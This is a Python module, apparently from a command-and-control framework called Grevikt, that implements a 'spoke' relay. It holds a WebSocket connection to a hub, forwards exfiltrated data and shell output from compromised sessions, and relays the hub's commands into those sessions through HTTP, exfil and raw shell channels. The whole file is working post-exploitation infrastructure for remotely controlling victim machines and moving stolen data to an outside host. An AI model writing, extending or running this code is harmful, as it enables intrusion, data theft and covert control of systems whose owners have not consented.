"""
Spoke-side hub client.

When GREVIKT_ROLE=spoke, this module maintains a persistent WebSocket
connection to the hub.  It:
  - Forwards local events (session_new, session_closed, exfil, loot) to hub
  - Receives commands from hub and executes them locally
  - Sends heartbeats every 30 s so the hub can detect disconnection
"""

import asyncio
import json
import time
from typing import Optional

import websockets.asyncio.client as _ws_client
from websockets.exceptions import ConnectionClosed

_hub_ws = None
_event_queue: Optional[asyncio.Queue] = None
_running = True


async def start(hub_url: str, spoke_id: str, secret: str):
    global _event_queue, _running
    _running = True
    _event_queue = asyncio.Queue(maxsize=4096)
    asyncio.ensure_future(_connect_loop(hub_url, spoke_id, secret))
    asyncio.ensure_future(_heartbeat_loop())

    # Register broadcast hook so local events are forwarded to hub
    from .state import _broadcast_hooks
    _broadcast_hooks.append(_event_hook)
    print(f"[spoke] client started, connecting to {hub_url}")


async def queue_event(event: dict):
    if _event_queue is not None:
        try:
            _event_queue.put_nowait(event)
        except asyncio.QueueFull:
            pass


async def _event_hook(event: dict):
    """Intercept broadcast_live() events and forward to hub."""
    etype = event.get("type", "")
    if etype == "session_new":
        from .state import shell_sessions
        sid = event.get("id", "")
        session = shell_sessions.get(sid)
        await queue_event({
            "type": "session_new",
            "data": {
                "id": sid,
                "addr": event.get("addr", ""),
                "os": event.get("os", getattr(session, "os_type", "") if session else ""),
                "hostname": getattr(session, "hostname", "") if session else "",
                "via": event.get("via", getattr(session, "via", "shell") if session else "shell"),
                "user_id": getattr(session, "user_id", "") if session else "",
                "connected_at": event.get("connected_at", int(time.time())),
            },
        })
    elif etype == "session_closed":
        await queue_event({
            "type": "session_closed",
            "session_id": event.get("id", ""),
        })
    elif etype == "exfil":
        await queue_event({"type": "exfil", "data": event})
    elif etype == "shell_output":
        await queue_event({
            "type": "shell_output",
            "session_id": event.get("session_id", ""),
            "output": event.get("output", ""),
        })


async def _connect_loop(hub_url: str, spoke_id: str, secret: str):
    global _hub_ws
    while _running:
        uri = f"{hub_url}?spoke_id={spoke_id}&secret={secret}"
        try:
            async with _ws_client.connect(uri, ping_interval=30, ping_timeout=60) as ws:
                _hub_ws = ws
                print(f"[spoke] connected to hub")
                await asyncio.gather(
                    _recv_loop(ws),
                    _send_loop(ws),
                    return_exceptions=True,
                )
        except Exception as e:
            print(f"[spoke] hub connection lost: {e}")
            _hub_ws = None
        await asyncio.sleep(5)


async def _recv_loop(ws):
    async for raw in ws:
        try:
            msg = json.loads(raw)
            await _handle_hub_msg(msg)
        except Exception as e:
            print(f"[spoke] recv error: {e}")


async def _send_loop(ws):
    """Drain the event queue and forward events to hub."""
    while True:
        try:
            event = await asyncio.wait_for(_event_queue.get(), timeout=5.0)
            await ws.send(json.dumps(event))
        except asyncio.TimeoutError:
            continue
        except ConnectionClosed:
            break
        except Exception as e:
            print(f"[spoke] send error: {e}")


def _collect_health() -> dict:
    health: dict = {}
    try:
        import psutil
        health["cpu_pct"]  = psutil.cpu_percent(interval=None)
        mem = psutil.virtual_memory()
        health["mem_pct"]  = mem.percent
        health["uptime_s"] = int(time.time() - psutil.boot_time())
    except Exception:
        pass
    try:
        import os
        health["version"] = os.environ.get("GREVIKT_VERSION", "unknown")
    except Exception:
        pass
    return health


async def _heartbeat_loop():
    while _running:
        await asyncio.sleep(30)
        await queue_event({"type": "heartbeat", **_collect_health()})


async def _handle_hub_msg(msg: dict):
    mtype = msg.get("type")

    if mtype == "command":
        sid = msg.get("session_id")
        cmd = msg.get("cmd", "")
        arg = msg.get("arg", "")
        await _run_local_command(sid, cmd, arg)

    elif mtype == "kill_session":
        sid = msg.get("session_id")
        if sid:
            from .state import close_session
            asyncio.ensure_future(close_session(sid))


async def _run_local_command(session_id: str, cmd: str, arg: str):
    from .state import shell_sessions, http_sessions_rev, http_pending_cmds
    session = shell_sessions.get(session_id)
    if not session:
        return
    cmd_str = f"{cmd}:{arg}" if arg else cmd
    via = getattr(session, "via", "shell")
    try:
        if via == "http":
            raw_sid = http_sessions_rev.get(session_id)
            if raw_sid:
                prev = http_pending_cmds.get(raw_sid, "")
                http_pending_cmds[raw_sid] = (prev + "\n" + cmd_str).strip() if prev else cmd_str
        elif via == "exfil":
            session.writer.write(f"<<<CMD:{cmd_str}>>>\n".encode())
            await session.writer.drain()
        else:
            session.writer.write(f"\x01C2:{cmd_str}\n".encode())
            await session.writer.drain()
    except Exception as e:
        print(f"[spoke] command error for {session_id}: {e}")
